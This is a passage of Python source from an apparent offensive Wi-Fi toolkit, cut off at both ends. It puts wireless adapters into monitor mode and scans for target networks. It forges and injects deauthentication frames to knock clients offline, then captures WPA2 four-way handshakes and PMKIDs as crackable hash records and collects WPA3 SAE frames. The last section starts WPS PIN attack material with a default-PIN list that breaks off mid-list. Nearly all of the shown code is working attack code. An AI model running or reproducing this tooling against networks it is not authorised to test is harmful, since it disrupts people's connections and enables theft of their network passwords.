            if rsn["pmkids"]:
                return rsn["pmkids"][0]
    return None


def beacon_info(frame: bytes) -> Optional[Dict[str, Any]]:
    """Parse beacon / probe-response into a network dict."""
    p = parse_80211(frame)
    if not p or p["ftype"] != 0 or p["subtype"] not in (5, 8):
        return None
    body = p["body"]
    if len(body) < 12:
        return None
    ies = parse_ies(body[12:])
    ssid_b = ies.get(0, [b""])[0]
    ssid = ssid_b.decode("utf-8", "replace")
    channel = None
    if 3 in ies and len(ies[3][0]) >= 1:
        channel = ies[3][0][0]
    rsn = parse_rsn(ies[48][0]) if 48 in ies else None
    wpa1 = False
    wps: Dict[str, Any] = {}
    for v in ies.get(221, []):
        if len(v) >= 4 and v[:4] == b"\x00\x50\xf2\x01":
            wpa1 = True
        if len(v) >= 4 and v[:4] == b"\x00\x50\xf2\x04":
            wps = parse_wps_ie(v)
    akm = rsn["akms"] if rsn else []
    wpa3 = 8 in akm
    transition = wpa3 and any(a in akm for a in (2, 4, 6))
    privacy = bool(body[10] & 0x10) if len(body) > 10 else False
    enc = "OPEN"
    if rsn or wpa1:
        enc = "WPA3" if (wpa3 and not transition) else ("WPA2/WPA3" if transition else "WPA2")
        if wpa1 and not rsn:
            enc = "WPA"
    elif privacy:
        enc = "WEP?"
    return {
        "bssid": mac_s(p["bssid"]),
        "ssid": ssid,
        "channel": channel,
        "akm": akm,
        "rsn": bool(rsn),
        "wpa1": wpa1,
        "wpa3": wpa3,
        "transition": transition,
        "privacy": privacy,
        "enc": enc,
        "wps": bool(wps),
        "wps_locked": bool(wps.get("locked")) if wps else False,
    }


def strip_link(linktype: int, frame: bytes) -> Optional[bytes]:
    """Remove radiotap and return the raw 802.11 frame."""
    if linktype == 127:  # IEEE802_11_RADIO
        if len(frame) < 4:
            return None
        rtlen = struct.unpack("<H", frame[2:4])[0]
        if rtlen < 8 or rtlen > len(frame):
            return None
        return frame[rtlen:]
    if linktype in (105, 163):  # IEEE802_11
        return frame
    if linktype == 1:  # ethernet - not supported
        return None
    return None


def iter_capture(path: Path) -> Iterator[Tuple[int, bytes]]:
    """Yield (linktype, frame) for pcap and pcapng files."""
    path = Path(path)
    with open(path, "rb") as f:
        head = f.read(4)
        if len(head) < 4:
            return
        f.seek(0)
        magic = struct.unpack("<I", head)[0]
        # ---------- classic pcap ----------
        if magic in (0xA1B2C3D4, 0xD4C3B2A1, 0xA1B23C4D, 0x4D3CB2A1):
            endian = "<" if magic in (0xA1B2C3D4, 0xA1B23C4D) else ">"
            gh = f.read(24)
            if len(gh) < 24:
                return
            linktype = struct.unpack(endian + "I", gh[20:24])[0]
            while True:
                ph = f.read(16)
                if len(ph) < 16:
                    break
                _ts, _tus, incl, _orig = struct.unpack(endian + "IIII", ph)
                data = f.read(incl)
                if len(data) < incl:
                    break
                yield linktype, data
            return
        # ---------- pcapng ----------
        if magic == 0x0A0D0D0A:
            f.seek(0)
            linktypes: Dict[int, int] = {}
            while True:
                bh = f.read(8)
                if len(bh) < 8:
                    break
                btype, blen = struct.unpack("<II", bh)
                if blen < 12:
                    break
                body = f.read(blen - 12)
                f.read(4)  # trailing length
                if len(body) < blen - 12:
                    break
                if btype == 1:  # IDB
                    lt = struct.unpack("<H", body[0:2])[0] if len(body) >= 2 else 127
                    linktypes[len(linktypes)] = lt
                elif btype == 6:  # EPB
                    if len(body) < 20:
                        continue
                    iface, _tsh, _tsl, caplen, _origlen = struct.unpack("<IIIII", body[0:20])
                    pkt = body[20:20 + caplen]
                    yield linktypes.get(iface, 127), pkt
                elif btype == 3:  # simple packet block
                    if len(body) < 4:
                        continue
                    origlen = struct.unpack("<I", body[0:4])[0]
                    yield linktypes.get(0, 127), body[4:4 + origlen]
            return
        # unknown magic: try to read as 22000? no
        return


def analyze_capture(path: Path) -> List[Dict[str, Any]]:
    """Extract handshake + PMKID hash records from a capture file."""
    path = Path(path)
    beacons: Dict[str, Dict[str, Any]] = {}
    ap_nonce: Dict[Tuple[str, str], bytes] = {}
    sta_frames: List[Dict[str, Any]] = []
    pmkids: List[Dict[str, Any]] = []
    sae_frames = 0

    for linktype, raw in iter_capture(path):
        fr = strip_link(linktype, raw)
        if not fr or len(fr) < 24:
            continue
        b = beacon_info(fr)
        if b:
            beacons[b["bssid"].lower()] = b
            continue
        p = parse_80211(fr)
        if not p:
            continue
        if p["ftype"] == 0 and p["subtype"] in (10, 11):
            # authentication frames -> SAE commit/confirm
            if len(p["body"]) >= 6 and struct.unpack("<H", p["body"][0:2])[0] == 3:
                sae_frames += 1
            continue
        if p["ftype"] != 2:
            continue
        e = find_eapol(fr)
        if not e:
            continue
        bssid = mac_s(p["bssid"]).lower()
        sta = mac_s(p["sta"]).lower()
        if e["ack"] and not e["has_mic"]:
            # M1 (from AP) -> contains ANonce and possibly PMKID
            ap_nonce[(bssid, sta)] = e["nonce"]
            pmk = extract_pmkid_from_keydata(e["key_data"])
            if pmk:
                pmkids.append({
                    "type": "01", "pmkid": pmk,
                    "ap": mac_b(bssid), "sta": mac_b(sta),
                    "essid": b"", "bssid": bssid, "sta_s": sta,
                })
        elif e["has_mic"] and e["ack"]:
            # M2 or M4 from STA, or M3 from AP
            d = {
                "bssid": bssid, "sta": sta, "eapol": e["eapol"],
                "mic": e["mic"], "nonce": e["nonce"], "keyver": e["key_ver"],
                "from_ap": bool(p["fromDS"]),
                "install": e["install"], "secure": e["secure"],
            }
            if p["fromDS"]:
                # M3: update ANonce
                ap_nonce[(bssid, sta)] = e["nonce"]
            else:
                sta_frames.append(d)

    # pair ANonce with STA eapol frames
    hashes: List[Dict[str, Any]] = []
    seen = set()
    for d in sta_frames:
        key = (d["bssid"], d["sta"], d["nonce"], d["mic"])
        if key in seen:
            continue
        seen.add(key)
        anonce = ap_nonce.get((d["bssid"], d["sta"]), b"")
        ssid = (beacons.get(d["bssid"]) or {}).get("ssid", "")
        if not anonce:
            # eapol nonce is the SNonce; try to find the AP nonce later (skip)
            continue
        rec = {
            "type": "02",
            "mic": d["mic"], "ap": mac_b(d["bssid"]), "sta": mac_b(d["sta"]),
            "essid": ssid.encode("utf-8", "replace"),
            "nonce": anonce, "eapol": d["eapol"],
            "keyver": d["keyver"],
            "msgpair": 0 if d["secure"] is False else 1,
            "ssid_str": ssid,
            "bssid": d["bssid"],
        }
        hashes.append(rec)

    for p_ in pmkids:
        ssid = (beacons.get(p_["bssid"]) or {}).get("ssid", "")
        p_["essid"] = ssid.encode("utf-8", "replace")
        p_["ssid_str"] = ssid
        hashes.append(p_)

    return hashes


# =====================================================================
#  interface / monitor mode handling
# =====================================================================

def iw_dev_list() -> List[Dict[str, str]]:
    """Parse `iw dev` into a list of {iface, phy, addr, type, channel}."""
    out = run_out(["iw", "dev"])
    ifaces: List[Dict[str, str]] = []
    cur: Dict[str, str] = {}
    for line in out.splitlines():
        m = re.match(r"^phy#(\d+)", line.strip())
        if m:
            if cur:
                ifaces.append(cur)
            cur = {"phy": "phy" + m.group(1)}
            continue
        m = re.match(r"^\s*Interface\s+(\S+)", line)
        if m:
            cur["iface"] = m.group(1)
            continue
        m = re.match(r"^\s*addr\s+([0-9a-fA-F:]{17})", line)
        if m:
            cur["addr"] = m.group(1).lower()
            continue
        m = re.match(r"^\s*type\s+(\S+)", line)
        if m:
            cur["type"] = m.group(1)
            continue
        m = re.match(r"^\s*channel\s+(\d+)\s+\((\d+)\s+MHz\)", line)
        if m:
            cur["channel"] = m.group(1)
            cur["freq"] = m.group(2)
            continue
    if cur:
        ifaces.append(cur)
    return [i for i in ifaces if "iface" in i]


def wifi_ifaces() -> List[str]:
    """List wireless interfaces (from /sys/class/net, fallback iw dev)."""
    found: List[str] = []
    base = Path("/sys/class/net")
    if base.is_dir():
        try:
            for d in sorted(base.iterdir()):
                phy = d / "phy80211"
                wirel = d / "wireless"
                if phy.exists() or wirel.exists():
                    found.append(d.name)
        except Exception:
            pass
    if not found:
        for i in iw_dev_list():
            if i.get("iface") and i["iface"] not in found:
                found.append(i["iface"])
    return found


def iface_info(iface: str) -> Dict[str, str]:
    for i in iw_dev_list():
        if i.get("iface") == iface:
            return i
    return {}


def iface_is_monitor(iface: str) -> bool:
    inf = iface_info(iface)
    return inf.get("type") == "monitor"


def iface_phy(iface: str) -> str:
    inf = iface_info(iface)
    phy = inf.get("phy")
    if phy:
        return phy
    try:
        p = Path("/sys/class/net") / iface / "phy80211" / "index"
        if p.exists():
            return "phy" + p.read_text().strip()
    except Exception:
        pass
    return "phy0"


def supports_monitor(iface: str) -> bool:
    phy = iface_phy(iface)
    out = run_out(["iw", "phy", phy, "info"])
    low = out.lower()
    return ("monitor" in low)


def driver_info(iface: str) -> str:
    try:
        link = Path("/sys/class/net") / iface / "device" / "driver"
        if link.exists():
            return os.path.basename(os.path.realpath(link))
    except Exception:
        pass
    return "?"


def set_channel(iface: str, channel: int) -> bool:
    for cmd in (["iw", "dev", iface, "set", "channel", str(channel)],
                ["iwconfig", iface, "channel", str(channel)]):
        rc, _out = run_rc(cmd)
        if rc == 0:
            return True
    return False


def hop_channels(iface: str, channels: Sequence[int], stop_evt: threading.Event,
                 dwell: float = 0.25) -> None:
    while not stop_evt.is_set():
        for ch in channels:
            if stop_evt.is_set():
                break
            set_channel(iface, ch)
            stop_evt.wait(dwell)


def kill_interferers() -> None:
    if has("airmon-ng"):
        run(["airmon-ng", "check", "kill"], root=True, timeout=15)
    else:
        for proc in ("wpa_supplicant", "dhcpcd"):
            pidof = run_out(["pidof", proc], root=True).strip()
            for pid in pidof.split():
                run(["kill", "-15", pid], root=True)


def mon_enable(iface: Optional[str] = None) -> Optional[Tuple[str, str]]:
    """Put an interface into monitor mode.

    Returns (mon_iface, base_iface) or None.
    Tries: airmon-ng -> iw interface add -> iw set type -> iwconfig.
    """
    if not iface:
        ifs = wifi_ifaces()
        if not ifs:
            bad("no wireless interface found")
            return None
        iface = ifs[0]

    if iface_is_monitor(iface):
        info("already in monitor mode: %s" % iface)
        return iface, iface

    before = set(i.get("iface") for i in iw_dev_list())
    # 1) airmon-ng
    if has("airmon-ng"):
        rc, out = run_rc(["airmon-ng", "start", iface], root=True, timeout=40)
        m = re.search(r"monitor mode (?:enabled|vif enabled) on\s+(\S+)", out, re.I)
        if rc == 0 and m:
            mon = m.group(1).strip(".")
            run(["ip", "link", "set", mon, "up"], root=True)
            ok("monitor mode on %s (airmon-ng)" % mon)
            return mon, iface
    # 2) iw dev add type monitor on the same phy
    phy = iface_phy(iface)
    name = iface + "mon"
    rc, out = run_rc(["iw", "dev", iface, "interface", "add", name,
                      "type", "monitor"], root=True)
    if rc == 0:
        run(["ip", "link", "set", name, "up"], root=True)
        ok("monitor interface created: %s" % name)
        return name, iface
    # 3) switch the iface type directly
    run(["ip", "link", "set", iface, "down"], root=True)
    rc, _out = run_rc(["iw", "dev", iface, "set", "type", "monitor"], root=True)
    if rc == 0:
        run(["ip", "link", "set", iface, "up"], root=True)
        ok("monitor mode on %s (iw set type)" % iface)
        return iface, iface
    run(["ip", "link", "set", iface, "up"], root=True)
    # 4) legacy iwconfig
    if has("iwconfig"):
        rc, _out = run_rc(["iwconfig", iface, "mode", "monitor"], root=True)
        if rc == 0:
            run(["ifconfig", iface, "up"], root=True)
            ok("monitor mode on %s (iwconfig)" % iface)
            return iface, iface
    bad("could not enable monitor mode on %s" % iface)
    if not supports_monitor(iface):
        hint("driver %s does not advertise monitor support (internal android wifi "
             "usually can't) -> use an external USB adapter with monitor firmware "
             "(ath9k / rtl8812au)" % driver_info(iface))
    return None


def mon_disable(mon: str, base: Optional[str] = None) -> None:
    if has("airmon-ng"):
        run(["airmon-ng", "stop", mon], root=True, timeout=20)
    if mon != base:
        run(["iw", "dev", mon, "del"], root=True)
    b = base or mon
    run(["ip", "link", "set", b, "down"], root=True)
    run(["iw", "dev", b, "set", "type", "managed"], root=True)
    run(["ip", "link", "set", b, "up"], root=True)
    ok("restored %s to managed mode" % b)


def ensure_managed(iface: str) -> None:
    if iface_is_monitor(iface):
        mon_disable(iface, iface)
    else:
        run(["ip", "link", "set", iface, "up"], root=True)


# =====================================================================
#  scanning
# =====================================================================

def freq_to_chan(freq: int) -> int:
    if 2412 <= freq <= 2472:
        return (freq - 2407) // 5
    if freq == 2484:
        return 14
    if 5000 <= freq <= 5900:
        return (freq - 5000) // 5
    if 5955 <= freq <= 7115:
        return (freq - 5950) // 5
    return 0


def parse_airodump_csv(path: Path) -> List[Dict[str, Any]]:
    nets: List[Dict[str, Any]] = []
    if not path.exists():
        return nets
    try:
        text = path.read_text(encoding="utf-8", errors="replace")
    except Exception:
        return nets
    reader = csv.reader(text.splitlines())
    for row in reader:
        if len(row) < 14:
            continue
        bssid = row[0].strip().lower()
        if not re.match(r"^([0-9a-f]{2}:){5}[0-9a-f]{2}$", bssid):
            continue
        try:
            channel = int(row[3].strip()) if row[3].strip() else 0
        except Exception:
            channel = 0
        try:
            rssi = int(row[8].strip())
        except Exception:
            rssi = -100
        privacy = row[5].strip()
        cipher = row[6].strip()
        auth = row[7].strip()
        ssid = row[13].strip()
        enc = "OPEN"
        if "WPA3" in auth or "SAE" in auth.upper():
            enc = "WPA3"
        elif "WPA2" in auth or "WPA2" in privacy:
            enc = "WPA2"
        elif "WPA" in auth or "WPA" in privacy:
            enc = "WPA"
        elif "WEP" in privacy:
            enc = "WEP"
        elif privacy and privacy != "":
            enc = privacy
        nets.append({
            "bssid": bssid, "ssid": ssid, "channel": channel, "rssi": rssi,
            "enc": enc, "cipher": cipher, "auth": auth, "privacy": privacy != "",
        })
    return nets


def parse_iw_scan(out: str) -> List[Dict[str, Any]]:
    nets: List[Dict[str, Any]] = []
    cur: Optional[Dict[str, Any]] = None
    for line in out.splitlines():
        if line.startswith("BSS "):
            if cur:
                nets.append(cur)
            m = re.match(r"BSS\s+([0-9a-fA-F:]{17})", line)
            cur = {"bssid": (m.group(1).lower() if m else ""), "ssid": "",
                   "channel": 0, "rssi": -100, "enc": "OPEN", "akm": [], "wps": False}
            continue
        if cur is None:
            continue
        s = line.strip()
        if s.startswith("freq:"):
            try:
                f = int(float(s.split(":")[1].strip()))
                cur["channel"] = freq_to_chan(f)
                cur["freq"] = f
            except Exception:
                pass
        elif s.startswith("signal:"):
            m = re.search(r"(-?\d+(?:\.\d+)?)", s)
            if m:
                cur["rssi"] = int(float(m.group(1)))
        elif s.startswith("SSID:"):
            cur["ssid"] = s.split(":", 1)[1].strip()
        elif s.startswith("RSN:") or s.startswith("WPA:"):
            cur["rsn"] = True
        elif "Authentication suites:" in s:
            a = s.split(":", 1)[1].upper()
            if "SAE" in a:
                cur["wpa3"] = True
            if "PSK" in a:
                cur["psk"] = True
        elif s.startswith("WPS:"):
            cur["wps"] = True
            if "Locked" in s:
                cur["wps_locked"] = True
        elif s.startswith("capability:"):
            if "Privacy" in s:
                cur["privacy"] = True
    if cur:
        nets.append(cur)
    for n in nets:
        if n.get("wpa3") and n.get("psk"):
            n["enc"] = "WPA2/WPA3"
        elif n.get("wpa3"):
            n["enc"] = "WPA3"
        elif n.get("rsn"):
            n["enc"] = "WPA2"
        elif n.get("privacy"):
            n["enc"] = "WEP"
    return nets


def scan_airodump(mon: str, seconds: int = 25, band: str = "abg",
                  channel: Optional[int] = None) -> List[Dict[str, Any]]:
    if not has("airodump-ng"):
        return []
    ensure_dirs()
    prefix = RUN_DIR / ("scan-" + ts_file())
    cmd = ["airodump-ng", "--band", band, "--write", str(prefix),
           "--output-format", "csv", "--write-interval", "1"]
    if channel:
        cmd += ["--channel", str(channel)]
    cmd.append(mon)
    proc = popen_bg(cmd, root=True, logfile=LOG_DIR / "airodump-scan.log")
    try:
        with Spinner("scanning channels (%ss)" % seconds):
            time.sleep(seconds)
    finally:
        stop_proc(proc)
    csv_path = Path(str(prefix) + "-01.csv")
    nets = parse_airodump_csv(csv_path)
    return nets


def scan_iw(iface: str) -> List[Dict[str, Any]]:
    if not has("iw"):
        return []
    rc, out = run_rc(["iw", "dev", iface, "scan"], root=True, timeout=40)
    return parse_iw_scan(out)


def scan_networks(mon: str, seconds: int = 25, band: str = "abg",
                  channel: Optional[int] = None) -> List[Dict[str, Any]]:
    """Scan with airodump-ng if present, else plain `iw dev scan`."""
    nets: List[Dict[str, Any]] = []
    if has("airodump-ng"):
        with Spinner("airodump-ng scan"):
            nets = scan_airodump(mon, seconds, band, channel)
        if not nets:
            info("airodump returned nothing, falling back to iw scan")
    if not nets:
        with Spinner("iw dev scan"):
            nets = scan_iw(mon)
        # iw scan does not need monitor iface; if monitor returns empty, try managed
        if not nets:
            ifs = [i for i in wifi_ifaces()]
            if ifs:
                nets = scan_iw(ifs[0])
    return nets


def merge_scan(loot: Loot, nets: Sequence[Dict[str, Any]]) -> int:
    added = 0
    for n in nets:
        b = (n.get("bssid") or "").lower()
        if not b:
            continue
        rec = {
            "bssid": b, "ssid": n.get("ssid") or "",
            "channel": n.get("channel") or 0,
            "rssi": n.get("rssi") if isinstance(n.get("rssi"), int) else None,
            "enc": n.get("enc") or ("WPA2" if n.get("rsn") else "?"),
            "cipher": n.get("cipher", ""),
            "auth": n.get("auth", ""),
            "wps": bool(n.get("wps")),
            "wps_locked": bool(n.get("wps_locked")),
            "wpa3": bool(n.get("wpa3")) or ("WPA3" in (n.get("enc") or "")),
            "transition": "WPA3" in (n.get("enc") or "") and "WPA2" in (n.get("enc") or ""),
        }
        if rec["ssid"]:
            loot.add_network(rec)
        else:
            loot.add_network(rec)
        added += 1
    loot.save()
    return added


def enc_color(enc: str) -> str:
    e = (enc or "").upper()
    if "WPA3" in e:
        return paint(enc.ljust(9), A.BMAGENTA)
    if "WPA2" in e:
        return paint(enc.ljust(9), A.BCYAN)
    if e.startswith("WPA"):
        return paint(enc.ljust(9), A.BYELLOW)
    if "WEP" in e:
        return paint(enc.ljust(9), A.BRED)
    return paint(enc.ljust(9), A.BGREEN)


def print_networks(nets: Sequence[Dict[str, Any]]) -> None:
    rows = []
    for i, n in enumerate(nets, 1):
        rssi = n.get("rssi")
        rssi_s = str(rssi) if rssi is not None else "?"
        try:
            rssi_col = A.BGREEN if int(rssi) > -60 else (A.BYELLOW if int(rssi) > -75 else A.BRED)
        except Exception:
            rssi_col = A.GRAY
        rows.append([
            paint(str(i).rjust(2), A.GRAY),
            n.get("bssid", ""),
            str(n.get("channel", "") or ""),
            paint(rssi_s.rjust(4), rssi_col),
            enc_color(n.get("enc", "")),
            paint("WPS" if n.get("wps") else " - ", A.BYELLOW if n.get("wps") else A.GRAY),
            paint(n.get("ssid") or "<hidden>", A.BWHITE, A.BOLD),
        ])
    table(["#", "BSSID", "CH", "RSSI", "ENC", "WPS", "SSID"], rows, "networks")


def show_loot_networks(loot: Loot) -> List[Dict[str, Any]]:
    nets = loot.nets()
    if not nets:
        warn("loot is empty - run a scan first")
        return []
    print_networks(nets)
    return nets


def pick_network(loot: Loot) -> Optional[Dict[str, Any]]:
    nets = show_loot_networks(loot)
    if not nets:
        return None
    try:
        ans = input(paint("  choose # or bssid: ", A.BOLD))
    except EOFError:
        return None
    ans = ans.strip()
    if not ans:
        return None
    if ans.isdigit():
        i = int(ans)
        if 1 <= i <= len(nets):
            return nets[i - 1]
        return None
    for n in nets:
        if n.get("bssid", "").lower().startswith(ans.lower()):
            return n
    for n in nets:
        if (n.get("ssid") or "") == ans:
            return n
    bad("no such network")
    return None


# =====================================================================
#  raw injection (works without aireplay-ng, pure python + AF_PACKET)
# =====================================================================

RADIOTAP_TX = b"\x00\x00\x08\x00\x00\x00\x00\x00"


def build_deauth(ap_mac: bytes, sta_mac: bytes, reason: int = 7) -> bytes:
    frame = (b"\xc0\x00" + b"\x00\x00" + sta_mac + ap_mac + ap_mac +
             b"\x00\x00" + struct.pack("<H", reason))
    return RADIOTAP_TX + frame


def raw_inject(iface: str, frames: Sequence[bytes], count: int = 1,
               gap: float = 0.02) -> bool:
    try:
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
        s.bind((iface, 0))
    except Exception as e:
        debug_log("raw_inject socket failed: %s" % e)
        return False
    try:
        for _ in range(count):
            for f in frames:
                try:
                    s.send(f)
                except Exception as e:
                    debug_log("send failed: %s" % e)
                    return False
                time.sleep(gap)
    finally:
        try:
            s.close()
        except Exception:
            pass
    return True


def debug_log(msg: str) -> None:
    if os.environ.get("WIPWN_DEBUG"):
        print(paint("[debug] " + msg, A.GRAY), file=sys.stderr)


def deauth_attack(mon: str, bssid: str, client: Optional[str] = None,
                  count: int = 8, use_aireplay: bool = True) -> int:
    """Send deauth frames. Returns the number of bursts attempted."""
    ap = mac_b(bssid)
    sta = mac_b(client) if client else b"\xff\xff\xff\xff\xff\xff"
    bursts = 0
    if use_aireplay and has("aireplay-ng"):
        cmd = ["aireplay-ng", "-0", str(count), "-a", mac_s(ap)]
        if client:
            cmd += ["-c", mac_s(sta)]
        cmd.append(mon)
        p = run(cmd, root=True, timeout=60)
        bursts += max(1, count)
        if p.returncode == 0:
            return bursts
    # fallback / extra: raw frames
    frames = [build_deauth(ap, sta, 7)]
    if client:
        frames.append(build_deauth(ap, mac_b("ff:ff:ff:ff:ff:ff"), 7))
    if raw_inject(mon, frames, count=max(1, count), gap=0.05):
        bursts += max(1, count)
    return bursts


# =====================================================================
#  capture: handshake / PMKID / SAE
# =====================================================================

import string as _string
import multiprocessing as _mp


def write_pcap_header(f) -> None:
    f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 127))


def sniff_into_pcap(iface: str, path: Path, seconds: float,
                    stop_evt: Optional[threading.Event] = None) -> int:
    """Capture raw 802.11 frames (radiotap linktype) into a pcap file."""
    try:
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
        s.bind((iface, 0))
    except Exception as e:
        debug_log("sniff socket: %s" % e)
        return 0
    s.settimeout(0.5)
    n = 0
    start = time.time()
    with open(path, "wb") as f:
        write_pcap_header(f)
        while time.time() - start < seconds:
            if stop_evt is not None and stop_evt.is_set():
                break
            try:
                raw = s.recv(65535)
            except socket.timeout:
                continue
            except Exception:
                break
            ts = time.time()
            f.write(struct.pack("<IIII", int(ts), int((ts % 1) * 1e6), len(raw), len(raw)))
            f.write(raw)
            n += 1
    try:
        s.close()
    except Exception:
        pass
    return n


def capture_handshake_pure(mon: str, bssid: str, channel: Optional[int],
                           seconds: int = 60, deauth: bool = True,
                           client: Optional[str] = None) -> Tuple[Optional[Path], List[Dict[str, Any]]]:
    """Sniff EAPOL frames in python, deauth in a thread."""
    if channel:
        set_channel(mon, channel)
    path = CAP_DIR / ("hs-%s-%s.cap" % (safe_name(bssid), ts_file()))
    ensure_dirs()
    stop_evt = threading.Event()
    res: Dict[str, Any] = {}

    def _sniff() -> None:
        res["n"] = sniff_into_pcap(mon, path, seconds, stop_evt)

    t = threading.Thread(target=_sniff, daemon=True)
    t.start()
    t0 = time.time()
    last = 0.0
    hits: List[Dict[str, Any]] = []
    while time.time() - t0 < seconds:
        if path.exists() and time.time() - t0 > 2:
            try:
                recs = analyze_capture(path)
                hs = [r for r in recs if r.get("type") == "02"]
                if hs:
                    hits = hs
                    break
            except Exception:
                pass
        if deauth and time.time() - last > 4:
            deauth_attack(mon, bssid, client, count=3, use_aireplay=True)
            last = time.time()
        time.sleep(0.8)
    stop_evt.set()
    t.join(timeout=4)
    if not hits:
        try:
            hits = [r for r in analyze_capture(path) if r.get("type") == "02"]
        except Exception:
            hits = []
    if hits:
        return path, hits
    return None, []


def capture_handshake(mon: str, bssid: str, channel: Optional[int] = None,
                      ssid: str = "", seconds: int = 90, deauth: bool = True,
                      client: Optional[str] = None,
                      use_airodump: Optional[bool] = None) -> Tuple[Optional[Path], List[Dict[str, Any]]]:
    """Capture a WPA2 4-way handshake for one AP.

    Returns (capture_path, [hash records]).
    """
    bssid = mac_s(mac_b(bssid)).lower()
    ensure_dirs()
    if use_airodump is None:
        use_airodump = has("airodump-ng")

    if not use_airodump:
        info("airodump-ng missing -> using built-in sniffer")
        return capture_handshake_pure(mon, bssid, channel, seconds, deauth, client)

    prefix = CAP_DIR / ("hs-%s-%s" % (safe_name(bssid), ts_file()))
    cmd = ["airodump-ng", "--bssid", bssid, "--write", str(prefix)]
    if channel:
        cmd += ["-c", str(channel)]
    cmd.append(mon)
    proc = popen_bg(cmd, root=True, logfile=LOG_DIR / "airodump-hs.log")
    t0 = time.time()
    last_deauth = 0.0
    recs: List[Dict[str, Any]] = []
    cap_path: Optional[Path] = None
    try:
        while time.time() - t0 < seconds:
            cap = Path(str(prefix) + "-01.cap")
            if cap.exists():
                cap_path = cap
                try:
                    all_recs = analyze_capture(cap)
                    hs = [r for r in all_recs if r.get("type") == "02"]
                    if hs:
                        recs = hs
                        break
                except Exception as e:
                    debug_log("analyze: %s" % e)
            if deauth and time.time() - last_deauth >= 5:
                deauth_attack(mon, bssid, client, count=4, use_aireplay=True)
                last_deauth = time.time()
            time.sleep(0.8)
    finally:
        stop_proc(proc)

    if not recs and cap_path and cap_path.exists():
        try:
            recs = [r for r in analyze_capture(cap_path) if r.get("type") == "02"]
        except Exception:
            pass
    if not recs:
        return None, []

    out: List[Dict[str, Any]] = []
    for r in recs:
        if not r.get("essid") and ssid:
            r["essid"] = ssid.encode("utf-8", "replace")
        if not r.get("ssid_str"):
            r["ssid_str"] = r.get("essid", b"").decode("utf-8", "replace") if isinstance(r.get("essid"), (bytes, bytearray)) else str(r.get("essid", ""))
        out.append(r)
    return cap_path, out


def hcxdumptool_version() -> str:
    if not has("hcxdumptool"):
        return ""
    return run_out(["hcxdumptool", "-v"], timeout=10).strip() or run_out(["hcxdumptool", "--version"], timeout=10).strip()


def pmkid_capture(mon: str, bssid: str, channel: Optional[int] = None,
                  seconds: int = 45, ssid: str = "") -> Tuple[Optional[Path], List[Dict[str, Any]]]:
    """PMKID capture with hcxdumptool (fallback: built-in sniffer)."""
    bssid = mac_s(mac_b(bssid)).lower()
    ensure_dirs()
    if not has("hcxdumptool"):
        warn("hcxdumptool not installed (pkg install hcxdumptool)")
        info("falling back to passive handshake sniffer for PMKID")
        path, recs = capture_handshake_pure(mon, bssid, channel, seconds, deauth=True)
        allr: List[Dict[str, Any]] = list(recs)
        if path and path.exists():
            allr += [r for r in analyze_capture(path) if r.get("type") == "01"]
        pm = [r for r in allr if r.get("type") == "01"]
        return path, pm

    out_path = CAP_DIR / ("pmkid-%s-%s.pcapng" % (safe_name(bssid), ts_file()))
    flt = RUN_DIR / ("filter-%s.txt" % safe_name(bssid))
    flt.write_text(bssid + "\n", encoding="utf-8")

    ver = hcxdumptool_version()
    modern = True
    m = re.search(r"(\d+)\.(\d+)", ver)
    if m:
        try:
            if (int(m.group(1)), int(m.group(2))) < (6, 2):
                modern = False
        except Exception:
            pass

    base = ["hcxdumptool", "-i", mon, "-o", str(out_path), "--enable_status=1"]
    if channel:
        base += ["-c", "%d%s" % (channel, "a" if channel > 14 else "b")]
    if modern:
        cmd = base + ["--filterlist_ap=%s" % flt, "--filtermode=2", "--disable_deauthentication"]
    else:
        cmd = base + ["--filterlist_ap=%s" % flt, "--filtermode=2"]

    proc = popen_bg(cmd, root=True, logfile=LOG_DIR / "hcxdumptool.log")
    try:
        with Spinner("PMKID hunting (%ss)" % seconds):
            time.sleep(seconds)
    finally:
        stop_proc(proc)

    recs: List[Dict[str, Any]] = []
    if out_path.exists() and out_path.stat().st_size > 0:
        if has("hcxpcapngtool"):
            h22 = CAP_DIR / ("pmkid-%s-%s.22000" % (safe_name(bssid), ts_file()))
            run(["hcxpcapngtool", "-o", str(h22), str(out_path)], timeout=120)
            if h22.exists():
                for line in h22.read_text(encoding="utf-8", errors="replace").splitlines():
                    r = parse_22000(line)
                    if r and r.get("type") == "01":
                        recs.append(r)
        if not recs:
            try:
                recs = [r for r in analyze_capture(out_path) if r.get("type") == "01"]
            except Exception as e:
                debug_log("pmkid analyze: %s" % e)

    for r in recs:
        if not r.get("essid") and ssid:
            r["essid"] = ssid.encode("utf-8", "replace")
        r["ssid_str"] = (r.get("essid") or b"").decode("utf-8", "replace") if isinstance(r.get("essid"), (bytes, bytearray)) else str(r.get("essid", ""))
    return (out_path if recs else None), recs


def count_sae_frames(path: Path) -> int:
    """Count SAE authentication frames (alg 3) in a 802.11 capture."""
    n = 0
    for linktype, raw in iter_capture(path):
        fr = strip_link(linktype, raw)
        if not fr or len(fr) < 28:
            continue
        fc0 = fr[0]
        if ((fc0 >> 2) & 0x3) != 0:
            continue
        subtype = (fc0 >> 4) & 0xF
        if subtype not in (11, 12):  # auth
            continue
        body = fr[24:30]
        if len(body) >= 2 and struct.unpack("<H", body[0:2])[0] == 3:
            n += 1
    return n


def capture_sae(mon: str, bssid: str, channel: Optional[int],
                seconds: int = 30) -> Tuple[Path, int]:
    """Capture SAE commit/confirm frames for a WPA3 (transition) target."""
    ensure_dirs()
    if channel:
        set_channel(mon, channel)
    path = CAP_DIR / ("sae-%s-%s.cap" % (safe_name(bssid), ts_file()))
    with Spinner("capturing SAE frames (%ss)" % seconds):
        sniff_into_pcap(mon, path, seconds)
    n = count_sae_frames(path)
    return path, n


# =====================================================================
#  WPS
# =====================================================================

def wps_checksum(digits: str) -> int:
    """Standard WSC PIN check digit (the last digit of a WPS PIN)."""
    accum = 0
    s = str(digits)
    # process from the right, alternating 3x and 1x weights
    rev = s[::-1]
    for i, ch in enumerate(rev):
        try:
            d = int(ch)
        except ValueError:
            continue
        accum += d * (3 if i % 2 == 0 else 1)
    return (10 - (accum % 10)) % 10


WPS_DEFAULT_PINS = [
    "12345670", "00000000", "11111111", "22222222", "33333333", "44444444",
    "55555555", "66666666", "77777777", "88888888", "99999999", "12345678",
    "87654321", "11223344", "44332211", "12341234", "01234567", "00000001",
